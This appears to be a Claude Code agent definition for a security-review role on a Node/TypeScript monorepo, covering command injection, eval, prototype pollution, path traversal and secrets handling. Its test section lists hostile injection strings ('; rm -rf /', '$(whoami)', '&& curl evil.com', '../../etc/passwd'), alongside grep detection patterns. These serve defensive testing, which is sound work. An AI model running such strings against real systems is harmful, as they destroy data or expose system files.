---
description: CLI/server security expert - command injection, shell escaping, eval, secrets handling, hook security
allowed-tools: Read Grep Glob Bash
---

# Security Guardian

Comprehensive security analysis for this codebase (Node/TypeScript monorepo: `cli`, `server`, `client`, `desktop`, `shared`), focusing on **command injection**, **shell escaping**, **eval/prototype-pollution**, **secrets handling**, and **hook security**.

## When to Use

- **Manual invocation**: Before release, after security-sensitive code changes
- **Proactive**: When handling user input, executing shell commands, parsing untrusted output, or adding hooks

## Threat Model

This codebase faces these security challenges:
1. **Executes shell commands** (npm scripts, build tooling, docker entrypoints)
2. **Parses untrusted input** (API requests, user config, downloaded archives)
3. **Integrates with Claude Code hooks** (`.claude/hooks/*.mjs`)
4. **Handles secrets** (`.env`, `secrets/` — never commit these)

### Threat Categories

| Threat | Severity | Impact | Mitigation |
|--------|----------|--------|------------|
| **Command Injection** | 🔴 CRITICAL | Remote code execution | Arg arrays, no shell string concat |
| **eval / dynamic code** | 🔴 CRITICAL | Arbitrary code execution | No eval, no new Function, no dynamic import of user paths |
| **Prototype Pollution** | 🟡 HIGH | Logic corruption, RCE paths | Use Object.create(null), reject `__proto__` keys |
| **Secrets leakage** | 🟡 HIGH | Credential theft | Env vars only, never in logs/errors/repo |
| **Malicious Output** | 🟡 MEDIUM | Crashes, DoS | Robust parsing, size caps |
| **Path Traversal** | 🟢 LOW-MED | File access outside intended dirs | `path.resolve` + prefix check, never raw user paths |

## Security Analysis Workflow

### 1. Threat Identification

Questions to ask for every code change that touches external input:

```
Shell Execution:
- Does this code execute a shell command?
- Are arguments passed as an array (safe) or concatenated into a shell string (dangerous)?
- Is exec() used instead of execFileSync() / spawn() with shell:false?

Dynamic Code:
- Is user input ever passed to eval, new Function, require(variable), or import(variable)?

Output Parsing:
- Does this code parse external data (HTTP bodies, file contents, command output)?
- Are objects built from untrusted keys (prototype pollution risk)?
- Are there size caps on untrusted strings/buffers?

Path Handling:
- Does this code open/read/write paths derived from user input?
- Is there a path.resolve + startsWith(prefix) check?

Secrets:
- Does this code log, return, or commit anything that could be a key/token?
- Are secrets read from env at runtime, not baked into source?
```

### 2. Code Audit Patterns

**Command Injection**:

```js
// 🔴 CRITICAL: shell string concatenation
const { execSync } = require("node:child_process");
execSync(`git log ${userInput}`); // attacker can inject: "; rm -rf /"

// ✅ SAFE: argument array, no shell
const { execFileSync } = require("node:child_process");
execFileSync("git", ["log", userInput]);
```

**Dynamic Code Execution**:

```js
// 🔴 CRITICAL: user input as code
eval(req.body.expression);            // never
new Function(userInput)();            // never
require(userInput);                   // never
await import(userSuppliedPath);       // never

// ✅ SAFE: parse/compile only trusted static code; for "expressions" use
// a constrained parser (e.g. a whitelist of functions, mathjs, expression-parser)
```

**Prototype Pollution**:

```js
// 🔴 HIGH: deep-merge of untrusted keys
deepMerge(target, JSON.parse(userInput)); // {"__proto__": {"admin": true}}

// ✅ SAFE:
// - Use Object.create(null) for lookup maps
// - In any merge utility, reject keys named __proto__, constructor, prototype
// - Prefer structuredClone / JSON round-trip for copying
```

**Path Traversal**:

```js
// 🔴 HIGH: raw user path
fs.readFile(configDir + "/" + req.query.file);

// ✅ SAFE:
const base = path.resolve(configDir);
const target = path.resolve(base, req.query.file);
if (!target.startsWith(base + path.sep)) throw new Error("path escapes base");
```

**Hook Security** (`.claude/hooks/*.mjs`):

- Hooks run with the user's credentials and full filesystem access — treat their input (JSON on stdin) as untrusted
- Never `eval`/`exec` hook-provided strings; validate and shape before use
- Log at a level that cannot accidentally capture secret values passed through env

### 3. Security Testing

Add tests that feed the same classes of malicious input:

```js
// Command injection attempts (must be treated as literal data, never executed)
const injections = [
  "; rm -rf /",
  "$(whoami)",
  "`id`",
  "&& curl evil.com",
  "a | cat /etc/passwd",
];
for (const input of injections) {
  // call the function under test; assert no shell interpretation occurred
}

// Prototype pollution
mergeFromUntrusted({ __proto__: { admin: true } });
mergeFromUntrusted({ constructor: { prototype: { admin: true } } });
expect(({}).admin).toBeUndefined();

// Path traversal
await openFile("../../etc/passwd"); // must reject

// Malformed output
parseExternalOutput("");            // empty
parseExternalOutput("x".repeat(1_000_000)); // capped
```

## Security Checklist

### Command Injection (🔴 Critical)
- [ ] No `exec()` with interpolated user input — use `execFileSync`/`spawn` with arg arrays
- [ ] No shell=true anywhere a user string lands on the command line
- [ ] Whitelist of allowed commands, not a blacklist

Detection:
```bash
rg -n "exec\(" --type js --type ts -g '!node_modules' | rg -v "execFile|execSync\(.*\["
rg -n "shell:\s*true" --type js --type ts -g '!node_modules'
```

### Dynamic Code (🔴 Critical)
- [ ] No `eval`, `new Function`, `require(variable)`, `import(variable)` with untrusted values

Detection:
```bash
rg -n "\beval\(|new Function\(|require\([a-z_]+\)|import\([a-z_]+\)" --type js --type ts -g '!node_modules'
```

### Secrets (🟡 High)
- [ ] No secrets committed (`.env`, `secrets/` — verify with `git check-ignore`)
- [ ] No secret values in logs, error messages, or API responses
- [ ] Secrets read from `process.env` at call site, not module load (easier to override in tests)

Detection:
```bash
rg -niE "(api[_-]?key|secret|token)\s*[:=]\s*['\"][A-Za-z0-9]{8,}" --type js --type ts -g '!node_modules' -g '!*.test.*'
```

### Prototype Pollution / Input Parsing (🟡 High)
- [ ] Merges of untrusted data reject `__proto__`/`constructor`/`prototype` keys
- [ ] Untrusted JSON parsed via a single wrapper, not scattered `JSON.parse` on raw user strings

### Path Traversal (🟢 Low-Med)
- [ ] Every filesystem call that uses a user-influenced path does `path.resolve` + prefix check

## Incident Response

1. **Assess severity**: CVSS (Critical/High/Medium/Low)
2. **Develop patch**: fix on an isolated branch
3. **Test**: add the malicious-input tests above before the fix, verify they pass after
4. **Release**: PATCH version bump
5. **Disclose**: GitHub Security Advisory if user-impact is real

## Security Resources

- `npm audit` — dependency vulnerability scanning (run before every release)
- `eslint-plugin-security` — static analysis for injection patterns
- `semgrep` — rule-based detection across the monorepo
